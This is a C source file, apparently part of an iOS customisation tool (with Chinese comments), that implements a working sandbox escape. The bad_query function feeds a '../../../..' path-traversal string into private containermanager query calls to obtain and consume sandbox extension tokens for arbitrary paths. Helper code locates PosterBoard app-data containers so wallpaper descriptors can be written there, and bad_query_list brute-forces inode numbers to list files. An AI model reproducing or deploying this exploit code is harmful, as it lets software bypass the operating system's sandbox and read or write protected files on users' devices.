#include "bad_query.h"
#include <stdio.h>
#include <stdlib.h>
#include <limits.h>
#include <dlfcn.h>
#include <errno.h>
#include <string.h>
#include <sys/stat.h>
#include <xpc/xpc.h>
#include <sys/mount.h>
#include <sys/fsgetpath.h>

typedef void *(*container_query_create_fn)(void);
typedef void (*container_query_set_class_fn)(void *, uint64_t);
typedef void (*container_query_set_identifiers_fn)(void *, xpc_object_t);
typedef void (*container_query_set_flags_fn)(void *, uint64_t);
typedef void (*container_query_set_part_fn)(void *, uint64_t);
typedef void (*container_query_set_part_domain_fn)(void *, const char *);
typedef void *(*container_query_get_single_result_fn)(void *);
typedef void (*container_query_free_fn)(void *);
typedef char *(*container_copy_sandbox_token_fn)(void *);
typedef int64_t (*sandbox_extension_consume_fn)(const char *);
typedef int (*sandbox_extension_release_fn)(int64_t);

// 下面这组只用于「按 bundle id 查容器路径」，不需要伪造 part_domain。
typedef const char *(*container_object_get_path_fn)(void *);
typedef void (*container_object_free_fn)(void *);
typedef int (*container_query_iterate_fn)(void *, void (^)(void *, void *));
typedef int (*container_error_get_errno_fn)(void *);
typedef const char *(*container_error_get_message_fn)(void *);

#define BAD_QUERY_ERR(fmt, ...) fprintf(stderr, "[bad_query] " fmt "\n", ##__VA_ARGS__)

// 最近一次失败时的 errno。Swift 侧会把它写进诊断日志，
// 用来区分「沙盒拒绝」（EPERM/EACCES）和「路径不存在」（ENOENT）。
static int g_bad_query_errno = 0;

int bad_query_last_errno(void) {
    return g_bad_query_errno;
}

int64_t bad_query(char* path, bool create, char *group_identifier, bool is_group) {
    g_bad_query_errno = 0;
    if (!path || path[0] != '/') return -255;
    if (!create) {
        struct stat st;
        if (lstat(path, &st) != 0) {
            g_bad_query_errno = errno;
            BAD_QUERY_ERR("lstat failed path=%s errno=%d (%s)", path, errno, strerror(errno));
            return -254;
        }
    }

    void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!mgr) {
        g_bad_query_errno = errno;
        BAD_QUERY_ERR("dlopen containermanager failed path=%s errno=%d (%s)", path, errno, strerror(errno));
        return -1;
    }

    container_query_create_fn query_create = (container_query_create_fn)dlsym(mgr, "container_query_create");
    container_query_set_class_fn query_set_class = (container_query_set_class_fn)dlsym(mgr, "container_query_set_class");
    container_query_set_identifiers_fn query_set_group_identifiers = (container_query_set_identifiers_fn)dlsym(mgr, "container_query_set_group_identifiers");
    container_query_set_flags_fn query_set_flags = (container_query_set_flags_fn)dlsym(mgr, "container_query_operation_set_flags");
    container_query_set_part_fn query_set_part = (container_query_set_part_fn)dlsym(mgr, "container_query_operation_set_part");
    container_query_set_part_domain_fn query_set_part_domain = (container_query_set_part_domain_fn)dlsym(mgr, "container_query_operation_set_part_domain");
    container_query_get_single_result_fn query_get_single_result = (container_query_get_single_result_fn)dlsym(mgr, "container_query_get_single_result");
    container_query_free_fn query_free = (container_query_free_fn)dlsym(mgr, "container_query_free");
    container_copy_sandbox_token_fn copy_sandbox_token = (container_copy_sandbox_token_fn)dlsym(mgr, "container_copy_sandbox_token");
    sandbox_extension_consume_fn consume_extension = (sandbox_extension_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");

    int64_t handle = -1;
    if (!query_create || !query_set_class || !query_set_group_identifiers || !query_set_flags || !query_set_part || !query_set_part_domain || !query_get_single_result || !query_free || !copy_sandbox_token || !consume_extension) {
        BAD_QUERY_ERR("missing symbols path=%s create=%d query_create=%p set_class=%p set_group=%p set_flags=%p set_part=%p set_part_domain=%p get_single=%p free=%p copy_token=%p consume=%p",
            path, create, (void *)query_create, (void *)query_set_class, (void *)query_set_group_identifiers, (void *)query_set_flags, (void *)query_set_part, (void *)query_set_part_domain, (void *)query_get_single_result, (void *)query_free, (void *)copy_sandbox_token, (void *)consume_extension);
        dlclose(mgr);
        return -1;
    }

    void *query = query_create();
    if (!query) {
        BAD_QUERY_ERR("query create failed path=%s", path);
        dlclose(mgr);
        return -2;
    }

    xpc_object_t identifier;
    if (group_identifier == NULL) {
        query_set_class(query, 13);
        identifier = xpc_string_create("systemgroup.com.apple.mobilegestaltcache");
    } else {
        query_set_class(query, 7);
        identifier = xpc_string_create(group_identifier);
    }
    query_set_group_identifiers(query, identifier);
    query_set_part(query, 3);
    char *part = NULL;
    if (group_identifier == NULL) {
        if (asprintf(&part, "../../../../../../../..%s", path) != -1) {
            query_set_part_domain(query, part);
        } else {
            BAD_QUERY_ERR("asprintf failed path=%s", path);
            xpc_release(identifier);
            query_free(query);
            dlclose(mgr);
            return -5;
        }
    } else {
        if (asprintf(&part, "../../../../../../../../..%s", path) != -1) {
            query_set_part_domain(query, part);
        } else {
            BAD_QUERY_ERR("asprintf failed group=%s path=%s", group_identifier, path);
            xpc_release(identifier);
            query_free(query);
            dlclose(mgr);
            return -5;
        }
    }

    if (is_group) {
        query_set_flags(query, 0x0000000800000000ULL);
    } else {
        query_set_flags(query, 0x0000008000000000ULL);
    }

    void *result = query_get_single_result(query);
    if (!result) {
        BAD_QUERY_ERR("daemon returned no result (denied?) path=%s part=%s", path, part);
        free(part);
        xpc_release(identifier);
        query_free(query);
        dlclose(mgr);
        return -3;
    }
    char *token = copy_sandbox_token(result);
    if (!token) {
        BAD_QUERY_ERR("daemon result contained no sandbox token path=%s part=%s", path, part);
        free(part);
        xpc_release(identifier);
        query_free(query);
        dlclose(mgr);
        return -4;
    }

    handle = consume_extension(token);
    free(token);
    free(part);
    xpc_release(identifier);
    query_free(query);

    dlclose(mgr);
    if (handle < 0) {
        BAD_QUERY_ERR("consume_extension failed path=%s handle=%lld", path, handle);
    }
    return handle;
}

void bad_query_release(int64_t handle) {
    if (handle < 0) return;
    sandbox_extension_release_fn release_extension = (sandbox_extension_release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    if (release_extension) release_extension(handle);
}

/*
 * 按 bundle id 问 containermanagerd 要这个 App 的容器绝对路径。
 *
 * 这是 3105 在低版本（不需要配对、不需要回环隧道）能直接导入的关键一步：
 * 它从不调用 lockdown，而是在本机用 `container_query_set_identifiers`
 * （注意不是 `..._set_group_identifiers`，那条只认组标识）＋
 * `container_query_iterate_results_sync` / `container_object_get_path`
 * 把 PosterBoard 的 **app-data 容器**路径拿回来，再往那里写描述符。
 *
 * 我们以前只会写 SystemGroup 那份容器，而真机取证显示：
 * 只有 app-data 那份里才有 `PBFPosterExtensionDataStoreSQLiteDatabase.sqlite3`、
 * `GalleryCache/`、`suggestionDescriptors/`、`staticdescriptors/` 这些索引；
 * SystemGroup 那份只有 `Extensions/<ext>/descriptors/`，写进去系统不会读。
 *
 * 容器类别（class）在不同 iOS 上没有公开数值，所以这里按候选值轮询，
 * 取第一个能落到 /var/mobile/Containers/Data/Application 下的结果。
 */
int bad_query_lookup_container(const char *bundle_id, char *out_path, int out_len) {
    g_bad_query_errno = 0;
    if (!bundle_id || bundle_id[0] == '\0' || !out_path || out_len <= 1) return -1;
    out_path[0] = '\0';

    // 句柄只开一次、不 dlclose：libsystem_containermanager 内部持有与
    // containermanagerd 的连接状态，反复卸载会让后续 bad_query() 拿到野指针。
    static void *mgr = NULL;
    if (!mgr) {
        mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    }
    if (!mgr) {
        g_bad_query_errno = errno;
        BAD_QUERY_ERR("lookup: dlopen failed errno=%d (%s)", errno, strerror(errno));
        return -2;
    }

    container_query_create_fn query_create = (container_query_create_fn)dlsym(mgr, "container_query_create");
    container_query_set_class_fn query_set_class = (container_query_set_class_fn)dlsym(mgr, "container_query_set_class");
    container_query_set_identifiers_fn query_set_identifiers = (container_query_set_identifiers_fn)dlsym(mgr, "container_query_set_identifiers");
    container_query_get_single_result_fn query_get_single_result = (container_query_get_single_result_fn)dlsym(mgr, "container_query_get_single_result");
    container_query_iterate_fn query_iterate = (container_query_iterate_fn)dlsym(mgr, "container_query_iterate_results_sync");
    container_query_free_fn query_free = (container_query_free_fn)dlsym(mgr, "container_query_free");
    container_object_get_path_fn object_get_path = (container_object_get_path_fn)dlsym(mgr, "container_object_get_path");
    container_object_free_fn object_free = (container_object_free_fn)dlsym(mgr, "container_object_free");

    if (!query_create || !query_set_class || !query_set_identifiers || !query_free || !object_get_path) {
        BAD_QUERY_ERR("lookup: missing symbols create=%p set_class=%p set_identifiers=%p get_path=%p",
            (void *)query_create, (void *)query_set_class, (void *)query_set_identifiers, (void *)object_get_path);
        return -3;
    }

    // `container_query_set_identifiers` 要的是**字符串数组**（XPC 里 identifiers 是 array）。
    // 传单个 string 是类型不符：轻则 containermanagerd 回错，重则客户端在
    // xpc_array_apply 上断言直接 abort。这里严格按数组构造。
    xpc_object_t identifier = xpc_string_create(bundle_id);
    if (!identifier) {
        return -4;
    }
    xpc_object_t identifiers = xpc_array_create(&identifier, 1);
    xpc_release(identifier);
    if (!identifiers) {
        return -4;
    }

    // container_class_t：APP=1（app-data 容器就在这类里）、DG=2、SYSTEM_GROUP=3、ANY=7。
    // container_part_t：APP=1、DATA=2。不设 part 时 get_single_result 可能回
    // `/var/containers/Bundle/Application/...`（那是代码包，不是壁纸库），
    // 所以 class × part 组合都试，并且优先收 `/Containers/Data/` 那种。
    static const uint64_t kClasses[] = {1, 2, 7, 3, 0};
    static const uint64_t kParts[] = {2, 0};
    // 回调块不能捕获 C 数组，结果放在这两个静态缓冲里（本函数不会被并发调用）。
    static char g_lookup_path[PATH_MAX];
    static char g_any_path[PATH_MAX];
    g_lookup_path[0] = '\0';
    g_any_path[0] = '\0';

    container_query_set_part_fn query_set_part =
        (container_query_set_part_fn)dlsym(mgr, "container_query_set_part");

    for (size_t c = 0; c < sizeof(kClasses) / sizeof(kClasses[0]) && g_lookup_path[0] == '\0'; c++) {
        for (size_t p = 0; p < sizeof(kParts) / sizeof(kParts[0]) && g_lookup_path[0] == '\0'; p++) {
            void *query = query_create();
            if (!query) continue;
            query_set_class(query, kClasses[c]);
            query_set_identifiers(query, identifiers);
            if (query_set_part) query_set_part(query, kParts[p]);

            void (^collect)(void *) = ^(void *object) {
                if (!object) return;
                const char *path = object_get_path(object);
                if (!path || path[0] != '/') return;
                // 只认真容器，相对路径 / 临时目录一律不要。
                if (strstr(path, "/Containers/") == NULL) return;
                // 首选 app-data 容器；另一份只作兜底记录。
                if (strstr(path, "/Containers/Data/") != NULL) {
                    if (g_lookup_path[0] == '\0') {
                        snprintf(g_lookup_path, sizeof(g_lookup_path), "%s", path);
                    }
                } else if (g_any_path[0] == '\0') {
                    snprintf(g_any_path, sizeof(g_any_path), "%s", path);
                }
            };

            if (query_iterate) {
                // 迭代回调的真实签名是 (container_object, error)：
                // 用带 error 的包装再转给 collect，避免参数个数对不上。
                void (^iterate_cb)(void *, void *) = ^(void *object, void *error) {
                    if (error) return;
                    collect(object);
                };
                query_iterate(query, iterate_cb);
            }
            if (g_lookup_path[0] == '\0' && query_get_single_result) {
                void *object = query_get_single_result(query);
                if (object) {
                    collect(object);
                    if (object_free) object_free(object);
                }
            }
            query_free(query);
        }
    }

    xpc_release(identifiers);

    if (g_lookup_path[0] == '\0' && g_any_path[0] != '\0') {
        snprintf(g_lookup_path, sizeof(g_lookup_path), "%s", g_any_path);
    }

    if (g_lookup_path[0] == '\0') {
        BAD_QUERY_ERR("lookup: containermanager returned no path for %s", bundle_id);
        return -5;
    }
    snprintf(out_path, (size_t)out_len, "%s", g_lookup_path);
    BAD_QUERY_ERR("lookup: %s -> %s", bundle_id, out_path);
    return 0;
}

char *bad_query_list(char *path, int64_t max_inode) {
    struct statfs sfs;
    if (statfs(path, &sfs) != 0) return NULL;
    fsid_t fsid = sfs.f_fsid;

    size_t cap = 65536;
    size_t length = 0;
    size_t path_length = strlen(path);

    char *out = malloc(cap);
    if (!out) return NULL;
    out[0] = '\0';

    char buf[1200];
    for (uint64_t ino = 1; ino <= max_inode; ino++) {
        ssize_t n = fsgetpath(buf, sizeof(buf), &fsid, ino);
        if (n <= 0) continue;

        const char *p = buf;
        if (strncmp(p, "/private/var/", 13) == 0) p += 8;
        if (strncmp(p, path, path_length) != 0 || p[path_length] != '/') continue;
        if (strchr(p + path_length + 1, '/')) continue;

        size_t need = strlen(p) + 2;
        if (length + need > cap) { cap *= 2; char *t = realloc(out, cap); if (!t) break; out = t; }
        length += snprintf(out + length, cap - length, "%s\n", p);
    }
    return out;
}
